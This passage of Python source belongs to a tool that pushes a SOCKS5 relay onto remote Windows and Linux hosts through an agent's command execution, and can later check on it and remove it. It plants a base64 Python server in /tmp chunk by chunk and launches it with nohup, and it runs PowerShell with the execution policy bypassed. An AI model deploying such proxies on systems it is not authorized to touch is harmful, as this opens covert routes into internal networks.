                error_log = run(_win_cmd(f"type {err_file} 2>nul"), timeout=20).strip()
            except Exception:
                pass
            detail = f" Error log: {error_log}" if error_log else (
                " No error log was written; the port may be busy or PowerShell "
                "may be restricted on this host."
            )
            raise RuntimeError(
                f"SOCKS5 server did not start within {PID_POLL_SECONDS}s.{detail}"
            )
        print(f"[SOCKS] {host}: server process is running (pid {pid})")

        listening = ""
        try:
            listening = run(_win_cmd(f"netstat -ano | findstr :{port}"), timeout=30)
        except Exception:
            pass
        if "LISTENING" not in listening.upper():
            print(
                f"[SOCKS] {host}: warning: netstat does not show LISTENING on :{port} "
                "(it may still be starting; re-check with socks status)"
            )

        ip = self._endpoint_ip(target, interfaceid)
        state, verify = _probe_through_proxy(ip, port)
        if state in ("ok", "target-refused"):
            verify = "OK - " + verify
        else:
            verify = "not verified - " + verify
        return self._summary_lines(host, ip, port, pid, "windows", verify)

    def _start_linux(self, session, executor, target, request, interfaceid):
        host = str(target.get("host") or target.get("name"))
        port = request.port
        run = lambda command, **kwargs: self._run_command(
            session, executor, target, command,
            interfaceid=interfaceid, debug=request.debug, **kwargs,
        )

        dirpath = "/tmp/" + MARKER
        b64_path = dirpath + "/z.b64"
        py_path = dirpath + "/" + self.LINUX_PY_NAME
        pid_file = dirpath + f"/zpt_socks_{port}.pid"

        python = "python3"
        if "python 3" not in run("python3 -V", timeout=20).casefold():
            if "python 3" in run("python -V", timeout=20).casefold():
                python = "python"
            else:
                raise RuntimeError(
                    "python3 is not available on the Linux host; the SOCKS "
                    "module requires Python 3 for the relay server"
                )

        run(f"mkdir -p {dirpath} && echo {PROBE_TOKEN}", timeout=20)
        payload = base64.b64encode(LINUX_SERVER_PY.encode("utf-8")).decode("ascii")
        max_key = int(executor.max_item_key_length or 4096)
        for attempt in range(3):
            chunks = self._plan_chunks(payload, max_key >> attempt)
            chunk_paths = [f"{dirpath}/z_c{i}.b64" for i in range(1, len(chunks) + 1)]
            expected = _expected_sizes(chunks, newline=1)
            detail = ""
            print(f"[SOCKS] {host}: planting server script ({len(chunks)} step(s))")
            # Stale files from a previous attempt or run must not leak into
            # the cat; chunk files are overwritten but z.b64 is rebuilt.
            run(f"rm -f {dirpath}/z_c*.b64 {b64_path}", timeout=20)
            for index, (chunk, path, want) in enumerate(
                zip(chunks, chunk_paths, expected), start=1
            ):
                # Every chunk goes to its own file with '>' and reports its
                # size: agents may re-execute temp-item commands, so '>>'
                # appends would duplicate chunks (same failure as on Windows).
                out = run(
                    f"printf '%s\\n' {chunk} >{path} && wc -c < {path}",
                    timeout=30,
                )
                got = _reported_size(out)
                if got != want:
                    detail = (
                        f"chunk {index}/{len(chunks)} file is {got} bytes, "
                        f"expected {want} - the command was truncated or "
                        "failed silently"
                    )
                    break
                print(f"[SOCKS] {host}: planting {index}/{len(chunks)}")
            if not detail:
                out = run(
                    f"cat {' '.join(chunk_paths)} >{b64_path} && wc -c < {b64_path}",
                    timeout=60,
                )
                got = _reported_size(out)
                want = sum(expected)
                if got != want:
                    detail = (
                        f"concatenated b64 is {got} bytes, expected {want} - "
                        "chunk files were lost or modified after planting"
                    )
            if not detail:
                break
            if attempt < 2:
                print(
                    f"[SOCKS] {host}: {detail}; retrying with smaller chunks "
                    f"(key limit {max_key >> (attempt + 1)})"
                )
            else:
                raise RuntimeError("planting failed: " + detail)

        decoded = run(f"base64 -d {b64_path} > {py_path} && echo {PROBE_TOKEN}", timeout=30)
        if PROBE_TOKEN not in decoded:
            raise RuntimeError("base64 decode failed on the host")
        run(f"rm -f {b64_path} {dirpath}/z_c*.b64", timeout=20)

        run(
            f"cd {dirpath} && nohup {python} {self.LINUX_PY_NAME} "
            f"--port {port} --bind {request.bind} --pidfile {pid_file} "
            f">{dirpath}/error.log 2>&1 &",
            nowait=True,
            timeout=30,
        )
        print(f"[SOCKS] {host}: launch issued (nowait), waiting for pid file")

        pid = self._wait_for_pid(lambda: run(f"cat {pid_file} 2>/dev/null", timeout=20))
        if pid is None:
            error_log = ""
            try:
                error_log = run(f"cat {dirpath}/error.log 2>/dev/null", timeout=20).strip()
            except Exception:
                pass
            detail = f" Error log: {error_log}" if error_log else (
                " No error log; the port may be busy."
            )
            raise RuntimeError(
                f"SOCKS5 server did not start within {PID_POLL_SECONDS}s.{detail}"
            )
        print(f"[SOCKS] {host}: server process is running (pid {pid})")

        listening = ""
        try:
            listening = run(
                f"ss -ltn 2>/dev/null | grep -w {port} "
                f"|| netstat -ltn 2>/dev/null | grep -w {port}",
                timeout=30,
            )
        except Exception:
            pass
        if not listening.strip():
            print(
                f"[SOCKS] {host}: warning: ss/netstat does not show a listener on "
                f":{port} (re-check with socks status)"
            )

        ip = self._endpoint_ip(target, interfaceid)
        state, verify = _probe_through_proxy(ip, port)
        if state in ("ok", "target-refused"):
            verify = "OK - " + verify
        else:
            verify = "not verified - " + verify
        return self._summary_lines(host, ip, port, pid, "linux", verify)

    # ----------------------------------------------------------------- status

    def _host_status(self, session, target, request):
        host = str(target.get("host") or target.get("name") or target.get("hostid"))
        interfaceid = self._agent_interface_id(target)
        port = request.port
        debug = request.debug
        lines = []
        with worker_executor(session) as executor:
            run = lambda command, **kwargs: self._run_command(
                session, executor, target, command,
                interfaceid=interfaceid, debug=debug, **kwargs,
            )
            os_type = self._detect_os(session, executor, target, interfaceid, debug)
            if os_type == "windows":
                dirpath = self._find_windows_dirpath(run, port)
                pid_file = dirpath + f"\\zpt_socks_{port}.pid"
                pid_output = run(_win_cmd(f"type {pid_file} 2>nul"), timeout=20).strip()
                pid = pid_output if pid_output.isdigit() else None
                if pid:
                    alive = run(
                        _win_cmd("tasklist /fo csv /nh | findstr /i powershell"),
                        timeout=30,
                    )
                    running = _pid_in_tasklist(alive, pid)
                else:
                    running = False
            else:
                dirpath = "/tmp/" + MARKER
                pid_file = dirpath + f"/zpt_socks_{port}.pid"
                pid_output = run(f"cat {pid_file} 2>/dev/null", timeout=20).strip()
                pid = pid_output if pid_output.isdigit() else None
                running = False
                if pid:
                    comm = run(f"ps -p {pid} -o comm= 2>/dev/null", timeout=30).strip()
                    running = "python" in comm.casefold()
        ip = self._endpoint_ip(target, interfaceid)
        if running:
            lines.append(f"[SOCKS] {host}: RUNNING pid={pid} endpoint={ip}:{port}")
        elif pid:
            lines.append(
                f"[SOCKS] {host}: NOT RUNNING (stale pid file, pid {pid} is gone)"
            )
        else:
            lines.append(f"[SOCKS] {host}: NOT INSTALLED (no pid file for port {port})")
        return lines

    # ------------------------------------------------------------------- stop

    def _host_stop(self, session, target, request):
        host = str(target.get("host") or target.get("name") or target.get("hostid"))
        interfaceid = self._agent_interface_id(target)
        port = request.port
        debug = request.debug
        stopped = None
        with worker_executor(session) as executor:
            run = lambda command, **kwargs: self._run_command(
                session, executor, target, command,
                interfaceid=interfaceid, debug=debug, **kwargs,
            )
            os_type = self._detect_os(session, executor, target, interfaceid, debug)
            if os_type == "windows":
                dirpath = self._find_windows_dirpath(run, port)
                ps1_path = dirpath + "\\" + self.WINDOWS_PS1_NAME
                pid_file = dirpath + f"\\zpt_socks_{port}.pid"

                pid_output = run(_win_cmd(f"type {pid_file} 2>nul"), timeout=20).strip()
                pid = pid_output if pid_output.isdigit() else None

                has_script = PROBE_TOKEN in run(
                    _win_file_exists_cmd(ps1_path), timeout=20
                )
                if has_script:
                    run(_win_cmd(
                        f"powershell -NoProfile -ExecutionPolicy Bypass -File {ps1_path} "
                        f"-Stop -Port {port}",
                    ), timeout=60)
                    stopped = pid
                elif pid:
                    run(_win_cmd(f"taskkill /F /PID {pid}"), timeout=30)
                    stopped = pid
                else:
                    print(f"[SOCKS] {host}: no pid file or script for port {port}")

                rule_name = f"ZPT_SOCKS_{port}"
                try:
                    run(_win_cmd(
                        f"netsh advfirewall firewall delete rule name={rule_name}",
                    ), timeout=30)
                except Exception:
                    pass
                run(_win_cmd(f"rmdir /s /q {dirpath}"), timeout=30)
                if stopped:
                    alive = run(
                        _win_cmd("tasklist /fo csv /nh | findstr /i powershell"),
                        timeout=30,
                    )
                    # The process is gone when tasklist no longer reports it;
                    # otherwise the stop attempt failed.
                    if _pid_in_tasklist(alive, stopped):
                        stopped = None
            else:
                dirpath = "/tmp/" + MARKER
                pid_file = dirpath + f"/zpt_socks_{port}.pid"
                pid_output = run(f"cat {pid_file} 2>/dev/null", timeout=20).strip()
                pid = pid_output if pid_output.isdigit() else None
                if pid:
                    run(f"kill {pid} 2>/dev/null", timeout=30)
                    stopped = pid
                else:
                    run(f"pkill -f '{MARKER}/{self.LINUX_PY_NAME}' 2>/dev/null", timeout=30)
                    print(f"[SOCKS] {host}: no pid file; attempted pkill fallback")
                run(f"rm -rf {dirpath}", timeout=30)
                if stopped:
                    comm = run(f"ps -p {stopped} -o comm= 2>/dev/null", timeout=30).strip()
                    # ps reports nothing once the process is gone.
                    if comm:
                        stopped = None
        if stopped:
            return [f"[SOCKS] {host}: proxy stopped (pid {stopped} terminated)"]
        return [f"[SOCKS] {host}: no running proxy for port {port}"]
